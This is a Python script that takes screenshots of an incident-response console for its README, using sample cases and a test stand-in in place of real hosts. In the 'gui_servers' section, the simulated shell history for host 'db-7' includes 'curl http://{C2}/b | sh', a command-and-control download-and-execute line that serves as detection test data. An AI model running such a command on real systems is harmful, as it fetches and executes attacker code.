#!/usr/bin/env python3
"""Takes the README's pictures of the console again. Run it when the console changed:

    python examples/make_pictures.py            # all of them
    python examples/make_pictures.py gui_hunt   # or some, by name

The console is the real one over the made-up samples. The pictures of an investigation come from a real run of the loop
(Invoke-AfaSweep.ps1), with the stand-in of the tests in place of the network: nothing is contacted. Needs Playwright
with Chromium, and PowerShell 7 for gui_investigate, gui_complete and gui_findings.
"""
import os, re, shutil, subprocess, sys, tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
os.chdir(ROOT)
sys.path[:0] = [str(ROOT), str(ROOT / "tests")]
from playwright.sync_api import sync_playwright
from test_console_navigation import _serve
from test_sweep import FAKE, deeper
from afa import opening
from afa.investigating import Investigations

HOST, CASE, FLEET = (ROOT / "examples" / n for n in ("sample-collection", "sample-case", "sample-fleet"))
# name: (what is open, the page, the whole page and not only the screen, what must be there first)
PAGES = {
    "gui_overview": ({"package": HOST}, "overview", True, ".view"),
    "gui_attack": ({"package": HOST}, "attack", True, ".view"),
    "gui_network": ({"package": HOST}, "network", False, "tbody tr"),
    "gui_campaign": ({"packages": CASE}, "c_overview", True, ".view"),
    "gui_graph": ({"packages": CASE}, "c_graph", False, "svg circle"),
    "attack_matrix": ({"packages": CASE}, "c_attack", True, ".view"),
    "gui_attack_path": ({"packages": CASE}, "c_path", True, ".view"),
    "gui_sysmon": ({"packages": CASE}, "host/WEB-01/sysmon", True, ".view"),
    "gui_memory": ({"packages": CASE}, "host/WEB-01/memory", False, ".view"),
    "gui_ransomware": ({"packages": CASE}, "host/DB-02/ransomware", False, ".view"),
    "gui_rare": ({"packages": FLEET}, "c_rare", False, ".find"),
    "gui_hunt": ({"packages": FLEET}, "c_hunt", False, "#hunt-tests"),
}
want = set(sys.argv[1:]) or {*PAGES, "gui_ask", "gui_start", "gui_investigate", "gui_complete", "gui_findings", "gui_servers", "report_preview"}
# what this computer has is nobody's business: the start page shows a Windows computer's usual places
opening.places = lambda: [{"name": n, "path": n} for n in ("Home folder", "Desktop", "Documents", "Downloads", "Drive C:", "Drive E:")]


def stand_in(folder):
    """The tests' stand-in, with one server that does not answer and a pause in which a picture can be taken. The domain controller is collected
    once more, 365 days back, and the stand-in brings what that would: its own log begins on 2026-04-18."""
    text = FAKE.replace("$c -like 'off-*'", "$c -eq 'fs-03'").replace("reason = 'no answer'", "reason = 'WinRM cannot complete the operation: the machine does not answer'")
    at = text.index("Add-Content -Path")
    (folder / "stand-in.ps1").write_text(text[:at] + "Start-Sleep -Milliseconds 2500\n" + text[at:], encoding="utf-8")
    env = {**os.environ, "FAKE_LOG": str(folder / "log"), "FAKE_CASE": str(deeper(folder / "hosts")), "FAKE_FLEET": str(FLEET), "FAKE_HITS": "db-02", "FAKE_STOP": "", "DOTNET_SYSTEM_GLOBALIZATION_INVARIANT": "1"}
    return lambda job, elevated: subprocess.Popen([shutil.which("pwsh"), "-NoProfile", "-NonInteractive", "-File", str(ROOT / "collector/Invoke-AfaInvestigateRun.ps1"), "-Job", str(job), "-Collector", str(folder / "stand-in.ps1")],
                                                  cwd=ROOT, env=env, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


with tempfile.TemporaryDirectory() as t, sync_playwright() as p:
    t = Path(t)
    os.environ["AFA_STATE_DIR"] = str(t / "state")
    browser, servers = p.chromium.launch(), {}

    def show(source, page, ready):
        key = str(source)
        if key not in servers:
            servers[key] = _serve(source)
        tab = browser.new_context(viewport={"width": 1380, "height": 900}, device_scale_factor=2, reduced_motion="reduce").new_page()
        # a path of this computer is shown as one on a Windows computer
        windows = lambda m: "C:\\\\Cases\\\\collections" + m.group(1).replace("/", "\\\\")
        tab.route(re.compile("/api/"), lambda r: (lambda a: r.fulfill(response=a, body=re.sub(re.escape(str(t / "out")) + r"((?:/[\w.\-]+)*)", windows, a.text())))(r.fetch(timeout=300000)))
        tab.goto(servers[key][1] + "#" + page)
        tab.wait_for_selector(ready)
        return tab

    def take(tab, name, whole=False):
        tab.wait_for_timeout(900)
        if name in want:
            tab.screenshot(path=ROOT / "examples" / f"{name}.png", full_page=whole)
            print(name)

    for name in [n for n in PAGES if n in want]:
        source, page, whole, ready = PAGES[name]
        tab = show(source, page, f"#main {ready}")
        if name == "gui_hunt":
            tab.set_viewport_size({"width": 1380, "height": 1560})
            tab.click("#hunt-tests>summary")
        take(tab, name, whole)

    if "gui_ask" in want:
        tab = show({"package": HOST}, "ask", "#main input")
        tab.fill("#main input", "How did the attacker establish persistence?")
        tab.click("#main button:has-text('Ask')")
        tab.wait_for_selector("text=grounded in")
        take(tab, "gui_ask")

    if want & {"gui_start", "gui_investigate", "gui_complete", "gui_findings"}:
        start = {"start": True, "out": t / "out", "investigations": Investigations(t / "out", start=stand_in(t), ready=lambda: "")}
        take(show(start, "s_start", "#main .view"), "gui_start")
    if want & {"gui_investigate", "gui_complete", "gui_findings"}:
        tab = show(start, "s_inv", "#au-go")
        for box, text in (("#au-host", "web-01"), ("#au-scope", "web-01\ndb-02\ndc-01\napp-07\napp-08\nfs-03"), ("#au-exclude", "plant-*.corp.example"), ("#au-by", "A. Analyst"), ("#au-case", "IR-2026-045")):
            tab.fill(box, text)
        tab.click("summary:has-text('Advanced options')")
        tab.uncheck("#au-account")
        tab.click("#au-go")
        tab.wait_for_selector("#complete .find", timeout=300000)
        take(tab, "gui_complete", True)
        tab.evaluate("show('s_inv')")
        tab.wait_for_selector("#au-run")
        take(tab, "gui_investigate", True)
        tab.evaluate("show('c_findings')")
        tab.wait_for_selector("#main details summary")
        tab.click("#main details:has-text('Finding') >> nth=0 >> summary")
        take(tab, "gui_findings")
    if "gui_servers" in want:               # the page's own run, with the tests' stand-in for the connections
        from test_serverruns import C2, HISTORY, in_a_thread
        said = {"web-9": HISTORY.replace("192.0.2.21", "db-7") + "ssh hmi-1\n", "db-7": f"curl http://{C2}/b | sh\nssh app-5\nssh out-1\n", "app-5": "ls\n", "esx-1": ""}
        tab = show({"start": True, "out": t / "out", "investigations": Investigations(t / "out", start=in_a_thread(said), ready=lambda: "")}, "s_srv", "#au-go")
        for box, text in (("#au-linux", "admin@web-9"), ("#au-lacc", "admin"), ("#au-esxi", "esx-1"), ("#au-exclude", "hmi-*"), ("#au-by", "A. Analyst"), ("#au-case", "IR-2026-046")):
            tab.fill(box, text)
        tab.check("#au-onward")
        tab.fill("#au-sscope", "10.0.0.0/24")
        tab.click("#au-go")
        tab.wait_for_selector("#complete .find", timeout=120000)
        tab.evaluate("show('s_srv')")
        tab.wait_for_selector("#au-run [data-servers]")
        take(tab, "gui_servers", True)
    if "report_preview" in want:
        subprocess.run([sys.executable, "-m", "afa.cli", "report", "--package", str(CASE / "web-01"), "--out", str(t / "report.html")], check=True, stdout=subprocess.DEVNULL)
        tab = browser.new_context(viewport={"width": 1040, "height": 1180}, device_scale_factor=2).new_page()
        tab.goto((t / "report.html").as_uri())
        take(tab, "report_preview")
    for server, _ in servers.values():
        server.should_exit = True
